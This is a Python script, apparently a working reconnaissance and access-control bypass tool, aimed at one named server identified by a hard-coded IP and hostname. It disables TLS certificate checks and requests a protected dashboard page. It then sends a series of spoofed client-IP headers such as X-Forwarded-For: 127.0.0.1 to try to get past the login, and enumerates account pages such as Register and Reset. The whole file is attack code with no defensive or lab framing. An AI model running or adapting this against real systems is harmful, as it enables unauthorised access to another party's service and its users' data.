import socket, ssl

IP = '65.82.130.38'; HOST = 'sftp.storedvalue.com'

def rawreq(path, method='GET', headers=None, body=b'', tmo=6):
    ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
    raw = socket.create_connection((IP, 443), timeout=tmo)
    s = ctx.wrap_socket(raw, server_hostname=HOST); s.settimeout(tmo)
    hs = [('Host', HOST),
          ('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120 Safari/537.36'),
          ('Accept', 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'),
          ('Accept-Language', 'en-US,en;q=0.9'),
          ('Connection', 'close')]
    if headers: hs = headers
    req = method + ' ' + path + ' HTTP/1.1\r\n' + ''.join('%s: %s\r\n' % (k, v) for k, v in hs) + '\r\n'
    s.sendall(req.encode() + body)
    d = b''
    while True:
        try: c = s.recv(65536)
        except Exception: break
        if not c: break
        d += c
        if len(d) > 300000: break
    s.close()
    head, _, b = d.partition(b'\r\n\r\n')
    return head, b

h, b = rawreq('/webclient/Dashboard.xhtml')
print('=== FULL HDR Dashboard.xhtml ===')
print(h.decode('latin1')[:700])
h, b = rawreq('/foo.xhtml')
print('=== foo.xhtml 404 body ===')
print(b[:400].decode('latin1', 'replace').replace('\n', ' ')[:400])

print('=== XFF bypass attempts on /webclient/Dashboard.xhtml ===')
variants = [
    ('X-Forwarded-For', '127.0.0.1'), ('X-Real-IP', '127.0.0.1'),
    ('X-Forwarded-For', '10.0.0.1'), ('Client-IP', '127.0.0.1'),
    ('X-Client-IP', '127.0.0.1'), ('X-Originating-IP', '127.0.0.1'),
    ('Forwarded', 'for=127.0.0.1'), ('X-Forwarded-Host', 'localhost'),
]
for k, v in variants:
    hs = [('Host', HOST), ('User-Agent', 'Mozilla/5.0 Chrome/120'),
          ('Accept', 'text/html'), ('Connection', 'close'), (k, v)]
    try:
        h, b = rawreq('/webclient/Dashboard.xhtml', headers=hs)
        lines = h.split(b'\r\n'); st = lines[0].decode('latin1') if lines else '?'
        loc = [l.decode('latin1') for l in lines if l.lower().startswith(b'location:')]
        print('%s=%s -> %s %s len=%d' % (k, v, st[:40], ' '.join(loc)[:60], len(b)))
    except Exception as e:
        print('%s=%s ERR %s' % (k, v, str(e)[:50]))

print('=== page names .xhtml (part1) ===')
for name in ['Home', 'Main', 'Welcome', 'Register', 'Forgot', 'Reset']:
    try:
        h, b = rawreq('/webclient/%s.xhtml' % name)
        st = h.split(b'\r\n', 1)[0].decode('latin1')
        loc = [l.decode('latin1') for l in h.split(b'\r\n') if l.lower().startswith(b'location:')]
        print('%s -> %s %s len=%d' % (name, st[:32], ' '.join(loc)[:55], len(b)))
    except Exception as e:
        print('%s ERR %s' % (name, str(e)[:40]))
